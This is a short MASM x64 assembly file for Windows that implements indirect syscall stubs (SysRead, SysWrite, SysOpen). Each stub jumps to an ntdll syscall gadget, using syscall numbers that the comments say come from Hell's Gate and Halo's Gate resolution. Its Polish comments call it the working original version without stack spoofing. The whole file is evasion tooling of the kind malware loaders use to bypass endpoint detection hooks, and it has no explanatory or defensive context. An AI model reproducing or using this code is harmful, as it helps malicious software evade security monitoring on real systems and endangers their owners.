; indirect.asm — lang: MASM x64, file: indirect.asm, target: Windows 10/11 x64
; indirect syscall via ntdll gadget — SSN from Hell's/Halo's Gate
; brak stack spoof — oryginalna wersja (działająca)

EXTERN g_ssn_read       :DWORD
EXTERN g_ssn_write      :DWORD
EXTERN g_ssn_open       :DWORD
EXTERN g_syscall_gadget :QWORD

.CODE

SysRead PROC
    mov  r10, rcx
    mov  eax, DWORD PTR [g_ssn_read]
    jmp  QWORD PTR [g_syscall_gadget]
SysRead ENDP

SysWrite PROC
    mov  r10, rcx
    mov  eax, DWORD PTR [g_ssn_write]
    jmp  QWORD PTR [g_syscall_gadget]
SysWrite ENDP

SysOpen PROC
    mov  r10, rcx
    mov  eax, DWORD PTR [g_ssn_open]
    jmp  QWORD PTR [g_syscall_gadget]
SysOpen ENDP

END